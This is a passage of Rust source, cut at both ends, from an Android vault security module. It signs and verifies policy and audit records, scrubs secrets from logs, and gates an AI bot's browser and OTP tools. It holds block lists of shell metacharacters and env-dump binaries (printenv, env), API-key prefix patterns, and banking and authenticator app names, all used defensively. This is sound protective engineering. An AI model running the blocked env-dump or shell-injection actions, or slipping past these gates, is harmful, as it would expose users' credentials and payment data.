            other => {
                return Err(format!("Unknown policy signerTier '{other}' rejected"));
            }
        }
        Ok(())
    }

    pub fn fail_closed_default() -> Self {
        Self {
            integrity_status: "tampered_fail_closed".to_string(),
            ..Self::default()
        }
    }

    pub fn integrity_key_unavailable() -> Self {
        Self {
            integrity_status: "integrity_key_unavailable".to_string(),
            ..Self::default()
        }
    }

    pub fn keys_changed_fail_closed() -> Self {
        Self {
            integrity_status: "vault_keys_changed".to_string(),
            ..Self::default()
        }
    }
}

/// FX-G1: Stable SHA-256 hex fingerprint of the JNI-injected 65-byte uncompressed
/// AndroidKeyStore EC P-256 `auth` public key (`KEY_ALIAS_AUTH`).
pub fn auth_pubkey_fingerprint_hex(pubkey_65: &[u8; 65]) -> String {
    hex::encode(Sha256::digest(pubkey_65))
}

/// FX-G1: Canonical ECDSA P-256 signing message for `bot_vault_items` metadata.
pub fn canonical_item_ecdsa_message(item_id: &str, row_version: u64, canonical_fields: &str) -> Vec<u8> {
    format!(
        "v21_2_item|v={VAULT_STATE_SCHEMA_VERSION}|id={item_id}|rv={row_version}|{canonical_fields}"
    )
    .into_bytes()
}

/// FX-G1: Canonical ECDSA P-256 signing message for `approved_origins`.
pub fn canonical_origins_ecdsa_message(vault_id: &str, row_version: u64, canonical_origins: &str) -> Vec<u8> {
    format!(
        "v21_2_origins|v={VAULT_STATE_SCHEMA_VERSION}|vid={vault_id}|rv={row_version}|{canonical_origins}"
    )
    .into_bytes()
}

/// FX-G1 Option (a) (`RT-13r`): Security-tier audit checkpoint signed with per-use-auth
/// ECDSA P-256 `KEY_ALIAS_AUTH` during existing biometric flows (0 extra prompts).
/// Entries appended after `checked_count` are reported honestly as `unverified_tail`.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AuditCheckpointRecord {
    pub schema_version: u32,
    pub checked_count: usize,
    pub last_entry_hash: String,
    pub auth_pubkey_fingerprint: String,
    pub ecdsa_signature_b64: String,
    pub created_at_ms: i64,
}

impl AuditCheckpointRecord {
    pub fn canonical_message(
        schema_version: u32,
        checked_count: usize,
        last_entry_hash: &str,
        auth_pubkey_fingerprint: &str,
    ) -> Vec<u8> {
        format!(
            "v21_2_audit_cp|v={schema_version}|cnt={checked_count}|hash={last_entry_hash}|fp={auth_pubkey_fingerprint}"
        )
        .into_bytes()
    }

    pub fn verify(&self, auth_pub: &[u8; 65], entries: &[VaultAuditEntry]) -> Result<usize, String> {
        let expected_fp = auth_pubkey_fingerprint_hex(auth_pub);
        if !constant_time_eq(expected_fp.as_bytes(), self.auth_pubkey_fingerprint.as_bytes()) {
            return Err("Audit checkpoint signed by different auth key fingerprint".into());
        }
        if self.checked_count == 0 || self.checked_count > entries.len() {
            return Err(format!(
                "Audit checkpoint count {} out of bounds for {} entries",
                self.checked_count,
                entries.len()
            ));
        }
        let target_entry = &entries[self.checked_count - 1];
        if !constant_time_eq(
            target_entry.entry_hash.as_bytes(),
            self.last_entry_hash.as_bytes(),
        ) {
            return Err("Audit checkpoint entry hash does not match security audit chain".into());
        }
        let msg = Self::canonical_message(
            self.schema_version,
            self.checked_count,
            &self.last_entry_hash,
            &self.auth_pubkey_fingerprint,
        );
        verify_ecdsa_p256_asn1(auth_pub, &msg, &self.ecdsa_signature_b64)?;
        Ok(entries.len().saturating_sub(self.checked_count))
    }
}

/// Verifies a native-issued policy-lowering authorization proof minted ONLY by Kotlin
/// after `BiometricPrompt` + `CryptoObject` (WS2/WS8 — JS cannot forge `{authenticated:true}`).
pub fn verify_native_policy_auth_proof(
    native_auth_secret: &[u8],
    nonce: &str,
    canonical_patch: &str,
    proof_hex: &str,
) -> bool {
    if native_auth_secret.len() < 16 || nonce.trim().len() < 12 || proof_hex.trim().len() != 64 {
        return false;
    }
    let msg = format!("v21_policy_lower:{nonce}:{canonical_patch}");
    let expected = hmac_sha256_hex(native_auth_secret, msg.as_bytes());
    constant_time_eq(expected.as_bytes(), proof_hex.trim().to_ascii_lowercase().as_bytes())
}

/// FX3: Verifies that every lowered guard in `pol` (relative to fail-closed defaults) is
/// explicitly authorized by the ECDSA-signed `canonical_policy_patch_digest` string so an
/// attacker cannot replay a signed auth patch for field A to lower field B.
pub fn verify_policy_matches_signed_auth_patch(
    pol: &VaultSecurityPolicy,
    signed_patch: &str,
    now_ms: i64,
) -> Result<(), String> {
    let parts: HashMap<&str, &str> = signed_patch
        .split('&')
        .filter_map(|kv| kv.split_once('='))
        .collect();
    let check_bool_lowered = |val: bool, key: &str| -> Result<(), String> {
        if !val && parts.get(key).copied() != Some("false") {
            return Err(format!(
                "ECDSA signed auth patch does not authorize lowering '{key}'"
            ));
        }
        Ok(())
    };
    check_bool_lowered(pol.phantom_terminal_tokens, "phantomTerminalTokens")?;
    check_bool_lowered(pol.multi_encoding_leak_blocker, "multiEncodingLeakBlocker")?;
    check_bool_lowered(pol.taint_guard_vault, "taintGuardVault")?;
    check_bool_lowered(pol.zero_pii_contacts, "zeroPiiContacts")?;
    check_bool_lowered(pol.biometric_required_sensitive, "biometricRequiredSensitive")?;
    check_bool_lowered(pol.mask_sensitive_browser_dom, "maskSensitiveBrowserDom")?;
    check_bool_lowered(pol.autofill_origin_binding, "autofillOriginBinding")?;
    if pol.unsafe_raw_mode_until_ms > now_ms {
        let has_raw_time = parts.contains_key("unsafeRawModeMinutes")
            || parts.contains_key("unsafeRawModeUntilMs");
        let expected_item = format!("\"{}\"", pol.unsafe_raw_mode_item_id);
        let item_matches = parts.get("unsafeRawModeItemId").copied() == Some(expected_item.as_str());
        if !has_raw_time || !item_matches {
            return Err("ECDSA signed auth patch does not authorize active Temp Raw Access item/window".into());
        }
    }
    Ok(())
}

/// Builds canonical patch string bound into Kotlin's native authorization proof.
pub fn canonical_policy_patch_digest(param: &serde_json::Value) -> String {
    let keys = [
        "phantomTerminalTokens",
        "multiEncodingLeakBlocker",
        "taintGuardVault",
        "zeroPiiContacts",
        "biometricRequiredSensitive",
        "maskSensitiveBrowserDom",
        "visionDuringFill",
        "autofillOriginBinding",
        "strictEgress",
        "unsafeRawModeUntilMs",
        "unsafeRawModeMinutes",
        "unsafeRawModeItemId",
        "unsafeRawModeBinaryPath",
        "unsafeRawModeBinarySha256",
        "unsafeRawModeAllowedHosts",
    ];
    let mut parts: Vec<String> = Vec::new();
    for k in keys {
        if let Some(v) = param.get(k) {
            parts.push(format!("{k}={v}"));
        }
    }
    parts.join("&")
}

/// Crash-safe atomic write (`temp` + `sync_all()` + `rename`, RT-27a).
pub fn write_policy_file_atomic(path: &Path, json_bytes: &[u8]) -> Result<(), String> {
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).map_err(|e| format!("create policy dir: {e}"))?;
    }
    let tmp = path.with_extension("tmp");
    {
        let mut f = std::fs::File::create(&tmp).map_err(|e| format!("create tmp policy: {e}"))?;
        f.write_all(json_bytes).map_err(|e| format!("write tmp policy: {e}"))?;
        f.sync_all().map_err(|e| format!("fsync tmp policy: {e}"))?;
    }
    std::fs::rename(&tmp, path).map_err(|e| format!("rename atomic policy: {e}"))?;
    Ok(())
}

/// WS9.3 (RT-26c): Strips ANSI escapes, newlines, tabs, and control characters from audit log fields
/// so untrusted labels or tool outputs cannot forge multi-line audit entries.
pub fn sanitize_audit_field(raw: &str, max_chars: usize) -> String {
    let stripped = strip_ansi_and_zero_width(raw);
    let mut out = String::with_capacity(stripped.len().min(max_chars));
    let mut prev_ws = false;
    for ch in stripped.chars() {
        if out.chars().count() >= max_chars {
            break;
        }
        if ch.is_control() || matches!(ch, '\r' | '\n' | '\t') {
            if !prev_ws {
                out.push(' ');
                prev_ws = true;
            }
        } else {
            out.push(ch);
            prev_ws = ch == ' ';
        }
    }
    out.trim().to_string()
}

/// WS9.3 (RT-26d): Prevents secret-shaped values pasted into a Vault item label from being logged
/// in plaintext inside the audit log (falls back to `item_id_only` identifier `vault:<id>`).
pub fn scrub_secret_from_label(label: &str, vault_id: &str) -> String {
    let clean = sanitize_audit_field(label, 96);
    let low = clean.to_ascii_lowercase();
    let looks_like_secret = low.starts_with("sk-")
        || low.starts_with("sk_")
        || low.starts_with("ghp_")
        || low.starts_with("gho_")
        || low.starts_with("xoxb-")
        || low.starts_with("aiza")
        || low.starts_with("akia")
        || low.contains("sk-ztc-")
        || low.contains("ac_phantom_")
        || (clean.len() >= 24 && !clean.contains(' ') && clean.chars().any(|c| c.is_ascii_digit()) && clean.chars().any(|c| c.is_ascii_alphabetic()));
    if looks_like_secret {
        let safe_id = sanitize_audit_field(vault_id, 48);
        if safe_id.is_empty() {
            "[REDACTED_VAULT_ITEM]".to_string()
        } else {
            format!("vault:{safe_id}")
        }
    } else {
        clean
    }
}

/// WS9.1 (RT-26a): Classifies whether an audit event belongs to the persistent Security Tier
/// (which is HMAC hash-chained and NEVER evicted by benign Activity ring floods).
pub fn is_security_tier_audit_event(action: &str, outcome: &str) -> bool {
    if outcome.eq_ignore_ascii_case("blocked") {
        return true;
    }
    let a = action.to_ascii_lowercase();
    a.starts_with("policy_")
        || a.starts_with("state_integrity_")
        || a.starts_with("session_taint")
        || a.starts_with("raise_key_")
        || a.starts_with("autofill_origin_")
        || a.starts_with("taint_")
        || a.starts_with("leak_")
        || a.starts_with("phantom_misplaced")
        || a.starts_with("proxy_origin_blocked")
        || a.starts_with("proxy_auth_rejected")
        || a.starts_with("proxy_endpoint_blocked")
        || a.starts_with("proxy_rate_limited")
        || a.starts_with("embargo_")
        || a.starts_with("vision_embargo_")
        || a.starts_with("cross_origin_frame_")
        || a.starts_with("mask_failed_closed")
        || a.starts_with("raw_mode_")
        || a.starts_with("tainted_unapproved_")
}

// ============================================================================
// FX1: Authenticated Security State MACs, Authoritative RAM, & Rollback Anchor
// ============================================================================

/// FX1: Computes an authenticated record MAC over
/// `table || \x1f || row_id || \x1f || schema_version || \x1f || row_version || \x1f || canonical_fields`.
pub fn compute_state_record_mac(
    integrity_key: &[u8],
    table: &str,
    row_id: &str,
    schema_version: u32,
    row_version: u64,
    canonical_fields: &str,
) -> String {
    let payload = format!(
        "{table}\x1f{row_id}\x1f{schema_version}\x1f{row_version}\x1f{canonical_fields}"
    );
    hmac_sha256_hex(integrity_key, payload.as_bytes())
}

pub fn verify_state_record_mac(
    integrity_key: &[u8],
    table: &str,
    row_id: &str,
    schema_version: u32,
    row_version: u64,
    canonical_fields: &str,
    mac_hex: &str,
) -> Result<(), String> {
    if integrity_key.len() < 16 {
        return Err("state_integrity_failed: integrity key unavailable".into());
    }
    if schema_version < VAULT_STATE_SCHEMA_VERSION {
        return Err(format!(
            "state_integrity_failed: schema version downgrade on {table}:{row_id} (got {schema_version})"
        ));
    }
    let trimmed = mac_hex.trim();
    if trimmed.len() != 64 {
        return Err(format!(
            "state_integrity_failed: missing or malformed MAC on {table}:{row_id}"
        ));
    }
    let expected = compute_state_record_mac(
        integrity_key,
        table,
        row_id,
        schema_version,
        row_version,
        canonical_fields,
    );
    if !constant_time_eq(expected.as_bytes(), trimmed.to_ascii_lowercase().as_bytes()) {
        return Err(format!(
            "state_integrity_failed: HMAC mismatch on {table}:{row_id} (possible SQLite tampering)"
        ));
    }
    Ok(())
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AuthenticatedStateEnvelope<T> {
    pub schema_version: u32,
    pub row_version: u64,
    pub payload: T,
    pub mac_hex: String,
    #[serde(default)]
    pub auth_ecdsa_sig_b64: String,
    #[serde(default)]
    pub auth_pubkey_fingerprint: String,
}

impl<T> AuthenticatedStateEnvelope<T> {
    pub fn seal<F>(
        integrity_key: &[u8],
        table: &str,
        row_id: &str,
        row_version: u64,
        payload: T,
        canonicalize: F,
    ) -> Self
    where
        F: FnOnce(&T) -> String,
    {
        let canon = canonicalize(&payload);
        let mac_hex = compute_state_record_mac(
            integrity_key,
            table,
            row_id,
            VAULT_STATE_SCHEMA_VERSION,
            row_version,
            &canon,
        );
        Self {
            schema_version: VAULT_STATE_SCHEMA_VERSION,
            row_version,
            payload,
            mac_hex,
            auth_ecdsa_sig_b64: String::new(),
            auth_pubkey_fingerprint: String::new(),
        }
    }

    pub fn verify_and_open<F>(
        self,
        integrity_key: &[u8],
        table: &str,
        row_id: &str,
        canonicalize: F,
    ) -> Result<(u64, T), String>
    where
        F: FnOnce(&T) -> String,
    {
        let canon = canonicalize(&self.payload);
        verify_state_record_mac(
            integrity_key,
            table,
            row_id,
            self.schema_version,
            self.row_version,
            &canon,
            &self.mac_hex,
        )?;
        Ok((self.row_version, self.payload))
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct VaultItemMacRecord {
    pub schema_version: u32,
    pub row_version: u64,
    pub mac_hex: String,
    #[serde(default)]
    pub auth_ecdsa_sig_b64: String,
    #[serde(default)]
    pub auth_pubkey_fingerprint: String,
}

/// FX1: Canonicalizes ALL security-relevant metadata of a `bot_vault_items` row,
/// covering `allowed_origin`, auth placement/header, scope, biometric requirement,
/// and endpoint/rate/pin/website policy stored in `hint`.
pub fn canonical_vault_item_security_fields(item: &ac_storage::BotVaultItemRecord) -> String {
    let scope = item.bot_scope_id.as_deref().unwrap_or("");
    let hint_trimmed = item.hint.trim();
    let hint_sec_summary = if let Ok(v) = serde_json::from_str::<serde_json::Value>(hint_trimmed) {
        let env_var = v.get("envVarName").and_then(|x| x.as_str()).unwrap_or("");
        let mut methods: Vec<String> = v
            .get("allowedMethods")
            .and_then(|x| x.as_array())
            .map(|a| {
                a.iter()
                    .filter_map(|x| x.as_str().map(|s| s.trim().to_ascii_uppercase()))
                    .collect()
            })
            .unwrap_or_default();
        methods.sort();
        let mut paths: Vec<String> = v
            .get("allowedPaths")
            .and_then(|x| x.as_array())
            .map(|a| {
                a.iter()
                    .filter_map(|x| x.as_str().map(|s| s.trim().to_string()))
                    .collect()
            })
            .unwrap_or_default();
        paths.sort();
        let rate_cap = v.get("rateCapPerMin").and_then(|x| x.as_u64()).unwrap_or(0);
        let max_req = v.get("maxRequests").and_then(|x| x.as_u64()).unwrap_or(0);
        let spki_pin = v.get("spkiPin").and_then(|x| x.as_str()).unwrap_or("");
        let mut websites: Vec<String> = v
            .get("websites")
            .and_then(|x| x.as_array())
            .map(|a| {
                a.iter()
                    .filter_map(|x| x.as_str().map(|s| s.trim().to_ascii_lowercase()))
                    .collect()
            })
            .unwrap_or_default();
        websites.sort();
        format!(
            "env={env_var}|methods={}|paths={}|rate={rate_cap}|maxReq={max_req}|pin={spki_pin}|sites={}",
            methods.join(","),
            paths.join(","),
            websites.join(","),
        )
    } else {
        String::new()
    };
    format!(
        "id={};lbl={};kind={};origin={};ptype={};phdr={};ks={};scope={};bio={};hsec={};hint={}",
        item.id,
        item.label,
        item.kind,
        item.allowed_origin,
        item.placement_type,
        item.placement_header,
        item.keystore_ref,
        scope,
        item.needs_biometric,
        hint_sec_summary,
        hint_trimmed,
    )
}

pub fn canonical_origins_payload(origins: &[String]) -> String {
    let mut sorted: Vec<String> = origins.iter().map(|s| s.trim().to_string()).collect();
    sorted.sort();
    sorted.dedup();
    sorted.join("\n")
}

/// FX5 + FX1: Binary-scoped Temp Raw Access grant persisted with HMAC authentication.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct RawAccessGrant {
    pub item_id: String,
    pub binary_path: String,
    pub binary_sha256: String,
    #[serde(default)]
    pub allowed_hosts: Vec<String>,
    pub expires_at_ms: i64,
    #[serde(default)]
    pub created_at_ms: i64,
}

pub fn canonical_raw_grants_payload(grants: &[RawAccessGrant]) -> String {
    let mut rows: Vec<String> = grants
        .iter()
        .map(|g| {
            let mut hosts: Vec<String> = g
                .allowed_hosts
                .iter()
                .map(|h| h.trim().to_ascii_lowercase())
                .collect();
            hosts.sort();
            format!(
                "item={};bin={};sha={};hosts={};exp={};ts={}",
                g.item_id,
                g.binary_path,
                g.binary_sha256.to_ascii_lowercase(),
                hosts.join(","),
                g.expires_at_ms,
                g.created_at_ms
            )
        })
        .collect();
    rows.sort();
    rows.join("\n")
}

/// Computes lowercase hex SHA-256 digest of a binary executable file on disk (FX5).
pub fn compute_file_sha256_hex(path: &Path) -> Result<String, String> {
    let bytes = std::fs::read(path)
        .map_err(|e| format!("raw_grant_binary_unreadable: cannot read '{}': {e}", path.display()))?;
    Ok(hex::encode(Sha256::digest(&bytes)))
}

/// FX5 (RT-09r / RT-16r): Verifies that `command` is a direct, non-shell invocation of the
/// exact owner-granted binary whose canonical path AND on-disk SHA-256 hash match `grant`.
///
/// Rejects:
/// - Any interactive shell, pipeline, subshell, chaining, redirection, or variable expansion
/// - Any shell / env-dump executable (`sh`, `bash`, `cmd`, `printenv`, `env`, `echo`, `printf`)
/// - Any path mismatch after canonicalization
/// - Any SHA-256 digest mismatch (tampered or swapped executable on disk)
pub fn verify_raw_grant_binary(
    command: &str,
    grant: &RawAccessGrant,
) -> Result<(std::path::PathBuf, Vec<String>), String> {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return Err("raw_grant_denied: empty command".into());
    }
    let grant_bin = grant.binary_path.trim();
    let grant_sha = grant.binary_sha256.trim().to_ascii_lowercase();
    if grant_bin.is_empty() || grant_sha.len() != 64 || !grant_sha.bytes().all(|b| b.is_ascii_hexdigit()) {
        return Err("raw_grant_denied: Temp Raw Access grant missing valid binary path or SHA-256 digest".into());
    }
    // Reject any shell composition, redirection, or variable expansion
    for bad in ["|", ";", "&", "`", "$(", "<", ">", "\n", "\r", "$", "%"] {
        if trimmed.contains(bad) {
            return Err(format!(
                "raw_grant_denied: Temp Raw Access never injects secrets into shell composition or expansion ('{bad}')"
            ));
        }
    }
    // Simple argv split (reject unbalanced quotes or escapes)
    let mut tokens: Vec<String> = Vec::new();
    let mut cur = String::new();
    let mut in_single = false;
    let mut in_double = false;
    for ch in trimmed.chars() {
        match ch {
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            c if c.is_whitespace() && !in_single && !in_double => {
                if !cur.is_empty() {
                    tokens.push(std::mem::take(&mut cur));
                }
            }
            _ => cur.push(ch),
        }
    }
    if in_single || in_double {
        return Err("raw_grant_denied: unbalanced quotes in command".into());
    }
    if !cur.is_empty() {
        tokens.push(cur);
    }
    let Some(cmd_exe) = tokens.first() else {
        return Err("raw_grant_denied: missing executable".into());
    };
    let basename = Path::new(cmd_exe)
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or(cmd_exe)
        .to_ascii_lowercase();
    const FORBIDDEN_SHELLS: &[&str] = &[
        "sh", "bash", "dash", "ash", "zsh", "ksh", "csh", "cmd", "cmd.exe", "powershell",
        "powershell.exe", "pwsh", "printenv", "env", "echo", "printf", "set", "export",
    ];
    if FORBIDDEN_SHELLS.contains(&basename.as_str()) {
        return Err(format!(
            "raw_grant_denied: interactive shell or env-dump binary '{basename}' is forbidden for Temp Raw Access"
        ));
    }

    let grant_path = Path::new(grant_bin);
    let canon_grant = std::fs::canonicalize(grant_path).map_err(|e| {
        format!(
            "raw_grant_denied: granted binary '{}' does not exist or cannot be canonicalized: {e}",
            grant_bin
        )
    })?;

    // Resolve `cmd_exe`: either explicit path or matching basename on PATH / grant_path
    let candidate_path = if cmd_exe.contains('/') || cmd_exe.contains('\\') {
        std::path::PathBuf::from(cmd_exe)
    } else if grant_path
        .file_name()
        .and_then(|s| s.to_str())
        .map(|s| s.eq_ignore_ascii_case(cmd_exe))
        .unwrap_or(false)
    {
        grant_path.to_path_buf()
    } else {
        return Err(format!(
            "raw_grant_denied: command executable '{cmd_exe}' does not match granted binary '{grant_bin}'"
        ));
    };

    let canon_cmd = std::fs::canonicalize(&candidate_path).map_err(|e| {
        format!(
            "raw_grant_denied: command binary '{}' cannot be resolved: {e}",
            candidate_path.display()
        )
    })?;
    if canon_cmd != canon_grant {
        return Err(format!(
            "raw_grant_denied: resolved binary '{}' != granted binary '{}'",
            canon_cmd.display(),
            canon_grant.display()
        ));
    }

    let actual_sha = compute_file_sha256_hex(&canon_cmd)?;
    if !constant_time_eq(actual_sha.as_bytes(), grant_sha.as_bytes()) {
        return Err(format!(
            "raw_grant_binary_hash_mismatch: executable '{}' SHA-256 changed on disk (denied)",
            canon_cmd.display()
        ));
    }
    Ok((canon_cmd, tokens[1..].to_vec()))
}

/// FX1 (RT-13k): Authenticated rollback anchor persisted outside `androidcode.db` so restoring
/// an older SQLite snapshot before a taint event can NEVER yield a clean session on restart.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct VaultRollbackAnchor {
    pub schema_version: u32,
    pub taint_epoch: u64,
    #[serde(default)]
    pub tainted_bot_ids: Vec<String>,
    #[serde(default)]
    pub security_audit_len: usize,
    #[serde(default)]
    pub security_audit_last_hash: String,
    #[serde(default)]
    pub mac_hex: String,
}

impl VaultRollbackAnchor {
    pub fn canonical_fields(&self) -> String {
        let mut bots = self.tainted_bot_ids.clone();
        bots.sort();
        bots.dedup();
        format!(
            "epoch={};tainted={};auditLen={};auditHash={}",
            self.taint_epoch,
            bots.join(","),
            self.security_audit_len,
            self.security_audit_last_hash
        )
    }

    pub fn sign(&mut self, integrity_key: &[u8]) {
        self.schema_version = VAULT_STATE_SCHEMA_VERSION;
        self.tainted_bot_ids.sort();
        self.tainted_bot_ids.dedup();
        self.mac_hex = compute_state_record_mac(
            integrity_key,
            "vault_runtime_anchor",
            "global",
            self.schema_version,
            self.taint_epoch,
            &self.canonical_fields(),
        );
    }

    pub fn verify(&self, integrity_key: &[u8]) -> Result<(), String> {
        verify_state_record_mac(
            integrity_key,
            "vault_runtime_anchor",
            "global",
            self.schema_version,
            self.taint_epoch,
            &self.canonical_fields(),
            &self.mac_hex,
        )
    }
}

/// FX1: Authoritative in-RAM Vault item representation (loaded ONCE from SQLite at startup,
/// never re-read from SQLite for runtime security decisions).
#[derive(Debug, Clone)]
pub struct RuntimeVaultItem {
    pub record: ac_storage::BotVaultItemRecord,
    pub row_version: u64,
    pub integrity_ok: bool,
    pub integrity_error: Option<String>,
}

/// FX-G6 (RT-29h): Duration to freeze all notification reads after a payment card fill (10 minutes).
pub const NOTIFICATION_FREEZE_AFTER_CARD_FILL_MS: i64 = 10 * 60 * 1000;
/// FX-G6 (RT-29g): Single-use native browser action approval lifetime (60 seconds).
pub const BROWSER_ACTION_APPROVAL_TTL_MS: i64 = 60 * 1000;
/// V21.3 H2 (RT-31a..e): Ephemeral RAM-only OTP handoff lifetime (5 minutes, fill-once).
pub const OTP_HANDOFF_TTL_MS: i64 = 5 * 60 * 1000;

/// V21.3 H2: RAM-only pending OTP handoff request metadata.
/// NEVER contains the typed OTP code and is NEVER persisted to SQLite, `.enc`, or logs.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PendingOtpHandoff {
    pub request_id: String,
    pub bot_id: String,
    pub target_origin: String,
    pub etld_plus_one: String,
    pub is_punycode: bool,
    pub document_id: String,
    pub field_locator: String,
    pub no_save_to_vault: bool,
    pub created_at_ms: i64,
    pub expires_at_ms: i64,
}

/// Extracts an approximate registrable domain (eTLD+1) for UI highlighting on OTP sheets.
pub fn extract_etld_plus_one(host: &str) -> String {
    let h = host.trim().trim_end_matches('.').to_ascii_lowercase();
    if h.is_empty()
        || h == "localhost"
        || h.parse::<std::net::IpAddr>().is_ok()
        || (h.starts_with('[') && h.ends_with(']'))
    {
        return h;
    }
    let parts: Vec<&str> = h.split('.').filter(|s| !s.is_empty()).collect();
    if parts.len() <= 2 {
        return h;
    }
    let last_two = format!("{}.{}", parts[parts.len() - 2], parts[parts.len() - 1]);
    const MULTI_SUFFIXES: &[&str] = &[
        "co.uk", "org.uk", "gov.uk", "ac.uk", "com.vn", "net.vn", "org.vn", "edu.vn", "gov.vn",
        "com.au", "net.au", "org.au", "co.jp", "ne.jp", "or.jp", "com.sg", "com.br", "co.kr",
        "com.cn", "com.tw", "com.hk", "co.in", "co.nz",
    ];
    if MULTI_SUFFIXES.contains(&last_two.as_str()) && parts.len() >= 3 {
        format!("{}.{last_two}", parts[parts.len() - 3])
    } else {
        last_two
    }
}

/// Returns true when a user chat message looks purely like a standalone 4–8 digit OTP reply
/// (allowing optional spaces or hyphens such as `123 456` or `123-456`).
pub fn looks_like_otp_chat_reply(text: &str) -> bool {
    let trimmed = text.trim();
    if trimmed.is_empty() || trimmed.len() > 16 {
        return false;
    }
    if !trimmed
        .chars()
        .all(|c| c.is_ascii_digit() || c == ' ' || c == '-')
    {
        return false;
    }
    let digit_count = trimmed.chars().filter(|c| c.is_ascii_digit()).count();
    (4..=8).contains(&digit_count)
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PendingBrowserAction {
    pub action_id: String,
    pub bot_id: String,
    pub origin: String,
    pub document_id: String,
    pub action_type: String,
    pub locator_fingerprint: String,
    pub sanitized_element_text: String,
    pub created_at_ms: i64,
    pub expires_at_ms: i64,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ApprovedBrowserAction {
    pub token: String,
    pub bot_id: String,
    pub document_id: String,
    pub action_type: String,
    pub locator_fingerprint: String,
    pub expires_at_ms: i64,
}

/// FX-G6 (RT-29g / RT-29h): Per-bot post-card-fill browser action & 3DS isolation gate state.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct BotBrowserActionGate {
    pub active_card_fill_origin: Option<String>,
    pub active_document_id: Option<String>,
    pub card_filled_at_ms: i64,
    pub user_only_3ds_origin: Option<String>,
    pub pending_actions: HashMap<String, PendingBrowserAction>,
    pub single_use_tokens: HashMap<String, ApprovedBrowserAction>,
}

/// Returns true for every current and future bot browser input/navigation/read tool that MUST
/// pass through `BotsManager::enforce_browser_action_gate`. Enforced by a Rust unit test over
/// `bot_self_tool_schemas()` + `bot_surpass_self_tool_schemas()`.
pub fn is_gated_browser_tool_name(tool_name: &str) -> bool {
    matches!(
        tool_name,
        "bot_open_in_app_browser"
            | "bot_browser_open_url"
            | "bot_browser_click"
            | "bot_browser_tap"
            | "bot_browser_key"
            | "bot_browser_submit"
            | "bot_browser_type"
            | "bot_browser_reload"
            | "bot_browser_back"
            | "bot_browser_forward"
            | "bot_browser_eval"
            | "bot_eval_js"
            | "bot_browser_read_dom"
            | "bot_read_dom"
            | "bot_browser_screenshot"
    )
}

/// Sanitizes untrusted page text shown inside the native post-fill action approval sheet
/// (strips control chars/newlines, collapses whitespace, caps at 40 chars).
pub fn sanitize_browser_element_text(raw: &str) -> String {
    let cleaned: String = raw
        .chars()
        .map(|c| if c.is_control() || c == '\n' || c == '\r' || c == '\t' { ' ' } else { c })
        .collect();
    cleaned
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .chars()
        .take(40)
        .collect()
}

/// Deterministic binding fingerprint for a pending/approved browser action (`{actionType, locator/coords/url}`).
pub fn browser_action_locator_fingerprint(tool_name: &str, args: &serde_json::Value) -> String {
    let selector = args.get("selector").and_then(serde_json::Value::as_str).unwrap_or("").trim();
    let x = args.get("x").and_then(serde_json::Value::as_i64).map(|v| v.to_string()).unwrap_or_default();
    let y = args.get("y").and_then(serde_json::Value::as_i64).map(|v| v.to_string()).unwrap_or_default();
    let key = args.get("key").and_then(serde_json::Value::as_str).unwrap_or("").trim();
    let url = args.get("url").and_then(serde_json::Value::as_str).unwrap_or("").trim();
    let file_path = args.get("file_path").and_then(serde_json::Value::as_str).unwrap_or("").trim();
    let query = args.get("query").and_then(serde_json::Value::as_str).unwrap_or("").trim();
    let site = args.get("site").and_then(serde_json::Value::as_str).unwrap_or("").trim();
    format!("t={tool_name}|s={selector}|xy={x},{y}|k={key}|u={url}|f={file_path}|q={query}|st={site}")
}

/// Mirrors Kotlin `OtpFilter.isHardDeniedPackage` for banking, wallet, authenticator, and password-manager apps.
pub fn is_bank_or_2fa_package(package_name: &str) -> bool {
    let pkg = package_name.trim();
    if pkg.is_empty() {
        return false;
    }
    const EXACT: &[&str] = &[
        "com.VCB",
        "com.vcb.digibank",
        "vn.com.techcombank.bb.app",
        "com.mbmobile",
        "com.vnpay.bidv",
        "com.vnpay.Agribank3g",
        "mobile.acb.com.vn",
        "com.vnpay.vpbankonline",
        "com.tpb.mb.gprsandroid",
        "com.sacombank.ewallet",
        "com.mservice.momotransfer",
        "vn.com.vng.zalopay",
        "vn.vnpay.wallet",
        "com.beeasy.toppay",
        "com.paypal.android.p2pmobile",
        "com.google.android.apps.walletnfcrel",
        "com.onepassword.android",
        "com.agilebits.onepassword",
        "com.x8bit.bitwarden",
        "keepass2android.keepass2android",
        "com.google.android.apps.authenticator2",
        "com.azure.authenticator",
        "com.authy.authy",
        "com.duosecurity.duomobile",
    ];
    if EXACT.contains(&pkg) {
        return true;
    }
    let lower = pkg.to_ascii_lowercase();
    [
        "bank",
        "wallet",
        "smartotp",
        "authenticator",
        "1password",
        "bitwarden",
        "keepass",
        "momo",
        "zalopay",
        "vnpay",
        "shopeepay",
    ]
    .iter()
    .any(|tok| lower.contains(tok))
}

/// Returns true if a browser typing/fill call targets an OTP / one-time-code input field.
pub fn is_otp_target_field(args: &serde_json::Value) -> bool {
    let ac = args
        .get("autocomplete")
        .and_then(serde_json::Value::as_str)
        .unwrap_or("")
        .to_ascii_lowercase();
    if ac.contains("one-time-code") || ac.contains("otp") {
        return true;
    }
    let im = args
        .get("inputmode")
        .or_else(|| args.get("inputMode"))
        .and_then(serde_json::Value::as_str)
        .unwrap_or("")
        .to_ascii_lowercase();
    let meta = ["selector", "name", "id", "label", "placeholder", "ariaLabel", "elementText"]
        .iter()
        .filter_map(|k| args.get(*k).and_then(serde_json::Value::as_str))
